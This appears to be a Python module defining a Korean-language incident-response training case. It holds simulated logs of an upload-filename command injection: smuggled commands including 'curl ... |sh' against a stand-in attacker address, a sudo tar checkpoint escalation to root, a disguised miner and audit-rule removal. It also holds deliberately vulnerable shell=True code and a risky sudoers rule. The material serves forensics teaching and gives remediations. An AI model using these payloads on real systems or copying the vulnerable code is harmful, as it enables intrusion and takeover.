"""사고 조사 연습의 서른아홉 번째 사건: 사진의 이름에 명령을 적어 보내 서버에 들어오고, 백업에 쓰던 tar로 관리자가 되었다."""

from lab.app_log import app_line
from lab.run_log import audit_rows

THIEF, SHOPPER, SUNDAY = "203.0.113.146", "198.51.100.7", 1826150400  # 2027-11-14 00:00 UTC
TRY, FIRST, SECOND = "a'.png", "a.png';id;sudo -l;'.png", "a.png';curl -s 203.0.113.146:8080|sh;'.png"
CONVERT = "convert '/srv/photos/{0}' -resize 300 '/srv/photos/small-{0}'"


def _app():
    day = "2027-11-14 "
    return "\n".join([
        app_line(day + "10:12:03", "login", "hana", ip=SHOPPER), app_line(day + "10:14:40", "upload", "hana", "cat.png", ip=SHOPPER), app_line(day + "13:40:19", "login", "minsu", ip="198.51.100.52"), app_line(day + "13:42:51", "upload", "minsu", "sofa-1.png", ip="198.51.100.52"),
        app_line(day + "22:03:10", "signup", "qwe1", ip=THIEF), app_line(day + "22:05:47", "upload", "qwe1", TRY, ok=False, ip=THIEF), app_line(day + "22:08:30", "upload", "qwe1", FIRST, ok=False, ip=THIEF),
        app_line(day + "22:11:02", "upload", "qwe1", SECOND, ok=False, ip=THIEF)]) + "\n"


APP = _app()


def _run():
    rows, serial = [], 5100
    for at, who, words, pid, ppid, exe in [
            ("01:14:41", "www-data", ["sh", "-c", CONVERT.format("cat.png")], 7001, 880, ""), ("01:14:41", "www-data", ["convert", "/srv/photos/cat.png", "-resize", "300", "/srv/photos/small-cat.png"], 7002, 7001, ""), ("04:42:52", "www-data", ["sh", "-c", CONVERT.format("sofa-1.png")], 7040, 880, ""), ("04:42:52", "www-data", ["convert", "/srv/photos/sofa-1.png", "-resize", "300", "/srv/photos/small-sofa-1.png"], 7041, 7040, ""),
            ("13:05:47", "www-data", ["sh", "-c", CONVERT.format(TRY)], 7090, 880, ""),
            ("13:08:30", "www-data", ["sh", "-c", CONVERT.format(FIRST)], 7102, 880, ""), ("13:08:30", "www-data", ["id"], 7104, 7102, ""), ("13:08:30", "www-data", ["sudo", "-l"], 7105, 7102, ""),
            ("13:11:02", "www-data", ["sh", "-c", CONVERT.format(SECOND)], 7120, 880, ""), ("13:11:02", "www-data", ["curl", "-s", "203.0.113.146:8080"], 7122, 7120, ""), ("13:11:02", "www-data", ["sh"], 7123, 7120, ""),
            ("13:14:25", "www-data", ["sudo", "/usr/bin/tar", "cf", "/dev/null", "/etc/hostname", "--checkpoint=1", "--checkpoint-action=exec=/bin/sh"], 7140, 7123, ""), ("13:14:25", "root", ["tar", "cf", "/dev/null", "/etc/hostname", "--checkpoint=1", "--checkpoint-action=exec=/bin/sh"], 7142, 7140, ""),
            ("13:14:26", "root", ["/bin/sh"], 7143, 7142, "/usr/bin/dash"), ("13:17:09", "root", ["/dev/shm/.c/kswapd0", "-c", "/dev/shm/.c/config.json"], 7160, 7143, "/dev/shm/.c/kswapd0")]:
        serial += 1
        hour, minute, second = map(int, at.split(":"))
        rows += audit_rows(SUNDAY + hour * 3600 + minute * 60 + second, serial, who, words, pid, ppid, exe=exe)
    last = f"audit({SUNDAY + 13 * 3600 + 19 * 60 + 55}.300:{serial + 1})"
    rows.append(f"type=CONFIG_CHANGE msg={last}: auid=4294967295 ses=4294967295 op=remove_rule key=\"web\" list=4 res=1\x1dAUID=\"unset\"")
    return "\n".join(rows) + "\n"


RUN = _run()
CODE = '''\
import logging
import os
import subprocess

from flask import Flask, abort, request

app = Flask(__name__)
FOLDER = "/srv/photos"
audit = logging.getLogger("audit")


@app.post("/photos")
def upload():
    photo = request.files["photo"]
    name = photo.filename.replace("/", "")
    if not name.endswith(".png"):
        abort(400)
    photo.save(os.path.join(FOLDER, name))
    done = subprocess.run(f"convert '{FOLDER}/{name}' -resize 300 '{FOLDER}/small-{name}'", shell=True)
    audit.info("what=upload user=%r target=%r ok=%s ip=%s", request.remote_user, name, done.returncode == 0, request.remote_addr)
    return "", 204
'''
RIGHTS = """\
# /etc/sudoers.d/backup : 밤마다 사진 폴더를 묶는다
www-data ALL=(root) NOPASSWD: /usr/bin/tar
"""
CLUES = [
    ("단서 1. 앱의 기록", "장터 앱이 남긴 일요일의 기록입니다. 시각은 한국 시각입니다. `target`은 사진의 이름입니다.", APP, "app_log"),
    ("단서 2. 실행한 프로그램의 기록", "같은 날 서버의 auditd가 남긴 기록입니다. 빈칸이나 따옴표가 든 값은 16진수로 적혀 있어 눈으로는 읽기 어렵습니다. 도구로 살펴보세요. 도구가 보여 주는 시각은 UTC입니다.", RUN, "run_log"),
    ("단서 3. 사진을 받는 코드", "받은 사진의 작은 그림을 만듭니다.", CODE, "code_checker"),
    ("단서 4. sudo 설정", "지난봄에 백업을 만들면서 넣은 파일입니다.", RIGHTS, "perm_tool"),
]
QUESTIONS = [
    ("공격자의 주소는?", [THIEF], "단서 2에는 주소가 없습니다. 단서 1에서 이상한 이름의 사진을 올린 사람을 찾으세요.", "실행 기록은 무엇을 했는지만, 앱의 기록은 누가 시켰는지만 압니다. 둘을 시각으로 이어야 합니다."),
    ("공격자가 명령을 숨겨 보낸 곳은 사진의 무엇?", ["이름", "파일 이름", "파일이름", "사진 이름", "filename", "사진의 이름"], "단서 1의 `target`을 보세요.", "사진의 내용은 살펴보면서 이름은 그대로 믿는 일이 많습니다. 이름도 보낸 사람이 적은 값입니다."),
    ("그 명령을 셸에 넘긴 줄은 코드의 몇 번째 줄?", ["19", "19행", "19번째"], "단서 3을 도구로 살펴보세요.", "이름을 작은따옴표로 감쌌지만, 이름 안에 작은따옴표가 있으면 감싼 것이 풀립니다. `subprocess.run([\"convert\", 받은 곳, \"-resize\", \"300\", 만들 곳])`처럼 목록으로 넘기면 셸을 거치지 않습니다."),
    ("처음으로 명령이 실행된 이름에서, `id` 다음에 실행한 명령은?", ["sudo -l", "sudo"], "단서 2의 도구 화면에서 '웹 서버의 계정으로 서버를 둘러봄'을 보세요.", "비밀번호 없이 관리자로 할 수 있는 일이 있는지 묻는 명령입니다. 답은 단서 4에 있습니다. 앱의 기록에는 이 업로드가 실패(`ok=False`)로 적혀 있지만, 그림을 못 만들었다는 뜻일 뿐 명령은 실행됐습니다."),
    ("관리자가 되는 데 빌려 쓴 프로그램은?", ["tar", "/usr/bin/tar"], "단서 4와, 단서 2에서 계정이 `root`로 바뀌는 곳을 보세요.", "`tar`에는 중간마다 다른 프로그램을 실행하는 기능(`--checkpoint-action`)이 있습니다. 관리자로 실행하게 허락하면 무엇이든 관리자로 실행할 수 있습니다."),
    ("관리자가 된 뒤에 실행한 프로그램의 이름은? (폴더는 빼고)", ["kswapd0"], "단서 2에서 `/dev/shm` 아래의 파일을 찾으세요.", "리눅스 커널의 일꾼과 이름이 같아 `ps`에서 눈에 띄지 않습니다. 진짜 `kswapd0`은 파일이 없습니다. `/dev/shm`은 메모리라 서버를 끄면 증거도 사라집니다."),
    ("그 뒤의 기록이 없는 까닭은 공격자가 이것을 지웠기 때문입니다. 무엇? (두 글자)", ["규칙", "rule", "감사 규칙", "기록 규칙"], "단서 2의 마지막 줄 `remove_rule`을 보세요.", "기록이 없다는 것이 아무 일도 없었다는 뜻은 아닙니다. 22시 19분 55초부터는 볼 수 없는 시간이라고 적어 두어야 합니다."),
]
STORY = [("일요일 22:03", "공격자가 장터 앱에 가입합니다."), ("22:05", "이름에 작은따옴표를 넣은 사진을 올려 보고, 실패하는 것을 봅니다. 이름이 어딘가에서 명령이 된다는 뜻입니다."), ("22:08", "이름에 `id`와 `sudo -l`을 적어 올립니다. 관리자로 `tar`를 쓸 수 있다는 것을 압니다."),
         ("22:11", "스크립트를 받아 바로 실행합니다."), ("22:14", "`tar`로 관리자의 셸을 엽니다."), ("22:17", "메모리에 놓은 채굴 프로그램을 커널의 일꾼처럼 이름 붙여 실행합니다."), ("22:19", "기록하는 규칙을 지웁니다."), ("월요일", "서버가 느리다는 연락을 받습니다.")]
TODO = ["서버를 끄지 말고 네트워크에서 뗍니다. `/dev/shm/.c`를 다른 곳에 복사한 다음에 다룹니다.", "관리자까지 갔으므로 서버를 새로 만듭니다. 서버에 있던 비밀 값도 모두 새로 만듭니다.", "`convert`는 셸 없이 인자 목록으로 부르고, 사진의 이름은 받지 말고 서버가 새로 짓습니다.",
        "`www-data`의 `sudo` 줄을 지웁니다. 백업은 다른 계정이 예약 작업으로 하고, 묶을 폴더까지 적은 스크립트 하나만 허락합니다.", "실행 기록을 다른 컴퓨터로 바로 보내고, 규칙은 다시 켤 때까지 못 바꾸게 잠급니다(`-e 2`).", "이름에 `;`나 따옴표가 든 업로드가 전에도 있었는지 앱의 기록을 거꾸로 찾습니다."]
